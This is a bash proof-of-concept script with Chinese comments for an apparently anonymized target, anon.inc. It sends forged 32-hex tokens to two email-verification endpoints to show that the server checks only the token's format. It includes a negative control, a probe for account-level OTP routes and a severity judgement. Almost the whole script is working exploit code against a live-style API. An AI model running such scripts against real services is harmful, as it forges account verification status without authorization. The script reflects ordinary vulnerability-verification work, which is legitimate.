#!/usr/bin/env bash
# anon.inc 类目标: 邮箱验证接口 token 只校验格式
# 用法: ./verify_email_token_format_bypass.sh https://api.anon.inc https://anon.inc
# 前置: 目标可达; 无需账号/Cookie; 本机有代理时用 --noproxy '*' 直连
set -u
API="${1:-https://api.anon.inc}"
ORIGIN="${2:-https://anon.inc}"
FAKE="0123456789abcdef0123456789abcdef"   # 任意 32 hex, 不复用真实 token
SHORT="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"    # 31 hex, 负控

req() { # $1=path
  curl -sS --noproxy '*' -i "$API$1" -H "Origin: $ORIGIN" -H 'Accept: application/json' \
    | sed -n '1p;/^{/p'
}

echo "== [1] 阳性: 伪造 32hex =="
req "/api/v1/account/verify-email?token=${FAKE}&type=1"
# 期望: HTTP/... 200 -> {"success":true,"type":"VERIFICATION_TYPE_WAITLIST"}

echo "== [2] 阳性: 大小写混写 =="
req "/api/v1/account/verify-email?token=0123456789ABCDEF0123456789ABCDEF&type=1"
# 期望: 200 {"success":true,...}  <- 仅格式匹配的旁证

echo "== [3] 负控: 31 位 =="
req "/api/v1/account/verify-email?token=${SHORT}&type=1"
# 期望: 400 {"message":"invalid token format"}
# 若这里也 200, 说明是网关/前端假回显, 本判断不成立

echo "== [4] 第二入口 =="
req "/api/v1/account/marketing/email/verify?token=${FAKE}"
# 期望: 200 {"success":true}

echo "== [5] 账号级 OTP 链存在性(本目标 404) =="
for p in "/api/v1/auth/email/verify" "/api/v1/auth/email/verify/send"; do
  echo -n "$p -> "; curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$API$p" -H "Origin: $ORIGIN"
done
# 404 Route not found => 无账号绑定面, 定级只能到 low

echo
echo "判据: [1][2][4] 均 success:true 且 [3] 为 400 -> 服务端只做格式校验, 验证状态可任意伪造"
echo "前端判据: chunk 内 VerifyEmailContent 仅 success!==true 才判失败, 故伪造链接显示 email-verified"
